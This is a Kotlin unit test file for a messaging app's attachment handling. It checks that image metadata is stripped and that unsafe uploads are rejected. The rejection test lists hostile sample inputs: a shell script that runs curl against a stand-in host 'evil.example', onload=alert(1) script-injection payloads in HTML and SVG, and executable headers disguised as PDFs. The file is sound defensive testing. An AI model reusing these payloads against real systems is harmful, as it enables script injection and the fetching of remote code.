package co.fallsoft.vipi

import co.fallsoft.vipi.media.AttachmentKind
import co.fallsoft.vipi.media.AttachmentRepository
import co.fallsoft.vipi.media.MediaContainerBounds
import java.awt.Color
import java.awt.image.BufferedImage
import java.io.ByteArrayOutputStream
import java.io.DataOutputStream
import java.io.File
import java.nio.ByteBuffer
import java.nio.ByteOrder
import java.nio.file.Files
import java.util.UUID
import java.util.zip.CRC32
import javax.imageio.ImageIO
import kotlinx.coroutines.runBlocking
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Before
import org.junit.Test

/**
 * Real-image, real-crypto JVM unit tests for [AttachmentRepository] and `MediaMetadataStripper`
 * verifying lossless EXIF/GPS/IPTC/XMP/comment stripping on `ENCRYPTED_FILE` images (JPEG, PNG,
 * WebP) and magic-byte/extension rejection of executables, scripts, and active HTML/SVG markup.
 */
class AttachmentMediaStripperUnitTest {
    private lateinit var cacheDir: File
    private lateinit var noBackupDir: File
    private lateinit var workDir: File
    private lateinit var repo: AttachmentRepository

    @Before
    fun setUp() {
        cacheDir = Files.createTempDirectory("vipi-stripper-cache").toFile()
        noBackupDir = Files.createTempDirectory("vipi-stripper-nobackup").toFile()
        workDir = Files.createTempDirectory("vipi-stripper-work").toFile()
        repo =
            AttachmentRepository(
                account = UUID.randomUUID(),
                cacheDir = cacheDir,
                noBackupFilesDir = noBackupDir,
            )
    }

    @After
    fun tearDown() {
        cacheDir.deleteRecursively()
        noBackupDir.deleteRecursively()
        workDir.deleteRecursively()
    }

    @Test
    fun prepareGenericFileStripsExifGpsIptcAndCommentsFromJpegInEncryptedFileMode() = runBlocking {
        val jpegWithMetadata = buildJpegWithExifIptcAndComment()
        val sourceFile = File(workDir, "vacation_gps.jpg").apply { writeBytes(jpegWithMetadata) }
        MediaContainerBounds.validateImageContainerBounds(sourceFile)

        val rawAscii = String(jpegWithMetadata, Charsets.ISO_8859_1)
        assertTrue(rawAscii.contains("Exif\u0000\u0000"))
        assertTrue(rawAscii.contains("PixelCameraMakeSecret"))
        assertTrue(rawAscii.contains("GPS:37.4220,-122.0841"))
        assertTrue(rawAscii.contains("Photoshop 3.0"))
        assertTrue(rawAscii.contains("PrivateCommentPayload"))

        // Seal as AttachmentKind.FILE (ENCRYPTED_FILE / mixed batch path) even with generic MIME!
        val manifest =
            repo.prepareFile(
                sourceFile = sourceFile,
                kind = AttachmentKind.FILE,
                displayFilename = "vacation_gps.jpg",
                declaredMime = "application/octet-stream",
            )
        assertEquals(AttachmentKind.FILE, manifest.kind)
        assertEquals("image/jpeg", manifest.contentType)
        assertEquals("vacation_gps.jpg", manifest.filename)
        assertTrue(manifest.original.plaintextBytes < jpegWithMetadata.size.toLong())

        val decrypted = repo.openLocal(manifest)
        val decoded = ImageIO.read(decrypted)
        assertNotNull("Stripped JPEG must decode cleanly via ImageIO", decoded)
        assertEquals(32, decoded.width)
        assertEquals(24, decoded.height)

        val strippedBytes = decrypted.readBytes()
        val strippedAscii = String(strippedBytes, Charsets.ISO_8859_1)
        assertFalse(strippedAscii.contains("Exif\u0000\u0000"))
        assertFalse(strippedAscii.contains("PixelCameraMakeSecret"))
        assertFalse(strippedAscii.contains("GPS:37.4220,-122.0841"))
        assertFalse(strippedAscii.contains("Photoshop 3.0"))
        assertFalse(strippedAscii.contains("PrivateCommentPayload"))
        assertJpegContainsNoMetadataMarkers(strippedBytes)
    }

    @Test
    fun prepareGenericFileStripsPngExifTextAndWebpExifXmpChunksLosslessly() = runBlocking {
        // 1. PNG with injected eXIf and tEXt metadata chunks
        val pngWithMeta = buildPngWithExifAndTextChunks()
        val pngFile = File(workDir, "receipt.png").apply { writeBytes(pngWithMeta) }
        val rawPngAscii = String(pngWithMeta, Charsets.ISO_8859_1)
        assertTrue(rawPngAscii.contains("SecretPngAuthor"))
        assertTrue(rawPngAscii.contains("PngGpsCoordinates"))

        val pngManifest =
            repo.prepareFile(
                sourceFile = pngFile,
                kind = AttachmentKind.FILE,
                displayFilename = "receipt.png",
                declaredMime = "image/png",
            )
        assertEquals("image/png", pngManifest.contentType)
        val decryptedPng = repo.openLocal(pngManifest)
        val decodedPng = ImageIO.read(decryptedPng)
        assertNotNull(decodedPng)
        assertEquals(20, decodedPng.width)
        assertEquals(16, decodedPng.height)
        val strippedPngAscii = String(decryptedPng.readBytes(), Charsets.ISO_8859_1)
        assertFalse(strippedPngAscii.contains("SecretPngAuthor"))
        assertFalse(strippedPngAscii.contains("PngGpsCoordinates"))
        assertFalse(strippedPngAscii.contains("eXIf"))
        assertFalse(strippedPngAscii.contains("tEXt"))

        // 2. WebP with VP8X (EXIF+XMP flags set) + VP8L + EXIF + XMP chunks
        val webpWithMeta = buildWebpWithExifAndXmp()
        val webpFile = File(workDir, "sticker.webp").apply { writeBytes(webpWithMeta) }
        val rawWebpAscii = String(webpWithMeta, Charsets.ISO_8859_1)
        assertTrue(rawWebpAscii.contains("WebpExifLocationSecret"))
        assertTrue(rawWebpAscii.contains("WebpXmpCameraSerial"))

        val webpManifest =
            repo.prepareFile(
                sourceFile = webpFile,
                kind = AttachmentKind.FILE,
                displayFilename = "sticker.webp",
                declaredMime = "image/webp",
            )
        assertEquals("image/webp", webpManifest.contentType)
        val decryptedWebp = repo.openLocal(webpManifest)
        val strippedWebpBytes = decryptedWebp.readBytes()
        val strippedWebpAscii = String(strippedWebpBytes, Charsets.ISO_8859_1)
        assertFalse(strippedWebpAscii.contains("WebpExifLocationSecret"))
        assertFalse(strippedWebpAscii.contains("WebpXmpCameraSerial"))
        assertFalse(strippedWebpAscii.contains("EXIF"))
        assertFalse(strippedWebpAscii.contains("XMP "))
        // VP8X flags byte is at offset 20 (12-byte RIFF/WEBP header + 8-byte VP8X chunk header)
        assertEquals(0, strippedWebpBytes[20].toInt() and 0x0C)
    }

    @Test
    fun prepareGenericFileRejectsExecutablesScriptsAndActiveHtmlSvgMarkup() = runBlocking {
        val payloads =
            listOf(
                Triple(
                    "invoice.pdf",
                    "application/pdf",
                    byteArrayOf(0x4D, 0x5A, 0x90.toByte(), 0x00, 0x03),
                ),
                Triple(
                    "linux.pdf",
                    "application/pdf",
                    byteArrayOf(0x7F, 0x45, 0x4C, 0x46, 0x02, 0x01),
                ),
                Triple(
                    "mac.bin",
                    "application/octet-stream",
                    byteArrayOf(0xCF.toByte(), 0xFA.toByte(), 0xED.toByte(), 0xFE.toByte(), 0x07),
                ),
                Triple(
                    "deploy.txt",
                    "text/plain",
                    "#!/bin/sh\ncurl http://evil.example/pwn\n".toByteArray(Charsets.UTF_8),
                ),
                Triple(
                    "utf8-bom-html.txt",
                    "text/plain",
                    byteArrayOf(0xEF.toByte(), 0xBB.toByte(), 0xBF.toByte()) +
                        "<html><body onload=alert(1)>hi</body></html>".toByteArray(Charsets.UTF_8),
                ),
                Triple(
                    "utf16le-svg.txt",
                    "text/plain",
                    byteArrayOf(0xFF.toByte(), 0xFE.toByte()) +
                        "<svg onload=alert(1)>".toByteArray(Charsets.UTF_16LE),
                ),
                Triple(
                    "prolog-svg.xml",
                    "application/xml",
                    "<?xml version=\"1.0\" encoding=\"UTF-8\"?><svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"/>"
                        .toByteArray(Charsets.UTF_8),
                ),
                Triple(
                    "comment-padded.txt",
                    "text/plain",
                    ("<!-- " + "a".repeat(220) + " --><body onload=\"alert(1)\">").toByteArray(
                        Charsets.UTF_8
                    ),
                ),
                Triple("app.apk", "application/octet-stream", "%PDF-1.7\nspoof".toByteArray()),
                Triple("page.html", "text/plain", "Plain text with html ext".toByteArray()),
                Triple(
                    "icon.svg",
                    "application/octet-stream",
                    "Plain text with svg ext".toByteArray(),
                ),
            )

        for ((filename, mime, bytes) in payloads) {
            val candidate =
                File(workDir, "unsafe-${UUID.randomUUID()}.bin").apply { writeBytes(bytes) }
            try {
                repo.prepareFile(
                    sourceFile = candidate,
                    kind = AttachmentKind.FILE,
                    displayFilename = filename,
                    declaredMime = mime,
                )
                fail("Expected AttachmentRepository.prepareFile to reject $filename ($mime)")
            } catch (_: IllegalArgumentException) {
                // Expected rejection
            }
        }

        val ciphertexts =
            File(noBackupDir, "attachments/${repo.account}").listFiles().orEmpty().filter {
                it.name.endsWith(".ciphertext")
            }
        assertTrue(
            "Rejected files must leave zero ciphertext blobs, found $ciphertexts",
            ciphertexts.isEmpty(),
        )
    }

    private fun buildJpegWithExifIptcAndComment(): ByteArray {
        val image = BufferedImage(32, 24, BufferedImage.TYPE_INT_RGB)
        for (y in 0 until 24) {
            for (x in 0 until 32) {
                image.setRGB(x, y, Color((x * 7) % 256, (y * 9) % 256, 180).rgb)
            }
        }
        val cleanJpeg =
            ByteArrayOutputStream().also { ImageIO.write(image, "jpg", it) }.toByteArray()
        val app1 =
            "Exif\u0000\u0000II*\u0000PixelCameraMakeSecret|GPS:37.4220,-122.0841"
                .toByteArray(Charsets.ISO_8859_1)
        val app13 = "Photoshop 3.0\u00008BIMPrivateIptc".toByteArray(Charsets.ISO_8859_1)
        val com = "PrivateCommentPayload".toByteArray(Charsets.ISO_8859_1)

        val out = ByteArrayOutputStream()
        out.write(cleanJpeg, 0, 2) // SOI FF D8
        writeJpegSegment(out, 0xE1, app1)
        writeJpegSegment(out, 0xED, app13)
        writeJpegSegment(out, 0xFE, com)
        out.write(cleanJpeg, 2, cleanJpeg.size - 2)
        return out.toByteArray()
    }

    private fun writeJpegSegment(out: ByteArrayOutputStream, marker: Int, payload: ByteArray) {
        val segLen = payload.size + 2
        out.write(0xFF)
        out.write(marker)
        out.write((segLen ushr 8) and 0xFF)
        out.write(segLen and 0xFF)
        out.write(payload)
    }

    private fun assertJpegContainsNoMetadataMarkers(bytes: ByteArray) {
        require(bytes.size >= 4 && bytes[0] == 0xFF.toByte() && bytes[1] == 0xD8.toByte())
        var pos = 2
        while (pos < bytes.size) {
            assertEquals(0xFF, bytes[pos].toInt() and 0xFF)
            pos++
            var marker = bytes[pos].toInt() and 0xFF
            pos++
            while (marker == 0xFF && pos < bytes.size) {
                marker = bytes[pos].toInt() and 0xFF
                pos++
            }
            if (marker == 0xD9 || marker == 0xDA) return
            if (marker == 0x01 || marker in 0xD0..0xD8) continue
            assertFalse("Unexpected metadata marker 0x${marker.toString(16)}", marker == 0xE1)
            assertFalse("Unexpected IPTC/APP marker 0x${marker.toString(16)}", marker in 0xE3..0xED)
            assertFalse("Unexpected COM marker", marker == 0xFE)
            val segLen = ((bytes[pos].toInt() and 0xFF) shl 8) or (bytes[pos + 1].toInt() and 0xFF)
            pos += segLen
        }
    }

    private fun buildPngWithExifAndTextChunks(): ByteArray {
        val img = BufferedImage(20, 16, BufferedImage.TYPE_INT_ARGB)
        for (y in 0 until 16) {
            for (x in 0 until 20) {
                img.setRGB(x, y, Color(40, x * 10, y * 12, 255).rgb)
            }
        }
        val cleanPng = ByteArrayOutputStream().also { ImageIO.write(img, "png", it) }.toByteArray()
        // Insert tEXt and eXIf chunks immediately before the final 12-byte IEND chunk
        val iendOffset = cleanPng.size - 12
        val out = ByteArrayOutputStream()
        out.write(cleanPng, 0, iendOffset)
        writePngChunk(out, "tEXt", "Author\u0000SecretPngAuthor".toByteArray(Charsets.ISO_8859_1))
        writePngChunk(out, "eXIf", "II*\u0000PngGpsCoordinates".toByteArray(Charsets.ISO_8859_1))
        out.write(cleanPng, iendOffset, 12)
        return out.toByteArray()
    }

    private fun writePngChunk(out: ByteArrayOutputStream, type: String, data: ByteArray) {
        val typeBytes = type.toByteArray(Charsets.ISO_8859_1)
        val crc =
            CRC32().apply {
                update(typeBytes)
                update(data)
            }
        val dos = DataOutputStream(out)
        dos.writeInt(data.size)
        dos.write(typeBytes)
        dos.write(data)
        dos.writeInt(crc.value.toInt())
        dos.flush()
    }

    private fun buildWebpWithExifAndXmp(): ByteArray {
        // VP8X payload (10 bytes): flags=0x0C (EXIF 0x08 | XMP 0x04), canvas 16x16 (15 stored LE24)
        val vp8x =
            byteArrayOf(
                0x0C,
                0x00,
                0x00,
                0x00,
                0x0F,
                0x00,
                0x00,
                0x0F,
                0x00,
                0x00,
            )
        // Minimal valid VP8L header byte (0x2F signature) + 4 bytes dimension/flags
        val vp8l = byteArrayOf(0x2F, 0x0F, 0xC0.toByte(), 0x03, 0x00, 0x00)
        val exif = "Exif\u0000\u0000WebpExifLocationSecret".toByteArray(Charsets.ISO_8859_1)
        val xmp = "<x:xmpmeta>WebpXmpCameraSerial</x:xmpmeta>".toByteArray(Charsets.ISO_8859_1)

        val chunks = ByteArrayOutputStream()
        writeWebpChunk(chunks, "VP8X", vp8x)
        writeWebpChunk(chunks, "VP8L", vp8l)
        writeWebpChunk(chunks, "EXIF", exif)
        writeWebpChunk(chunks, "XMP ", xmp)
        val body = chunks.toByteArray()

        val riff = ByteBuffer.allocate(12 + body.size).order(ByteOrder.LITTLE_ENDIAN)
        riff.put("RIFF".toByteArray(Charsets.ISO_8859_1))
        riff.putInt(4 + body.size)
        riff.put("WEBP".toByteArray(Charsets.ISO_8859_1))
        riff.put(body)
        return riff.array()
    }

    private fun writeWebpChunk(out: ByteArrayOutputStream, fourcc: String, payload: ByteArray) {
        val hdr = ByteBuffer.allocate(8).order(ByteOrder.LITTLE_ENDIAN)
        hdr.put(fourcc.toByteArray(Charsets.ISO_8859_1))
        hdr.putInt(payload.size)
        out.write(hdr.array())
        out.write(payload)
        if ((payload.size and 1) == 1) out.write(0)
    }
}
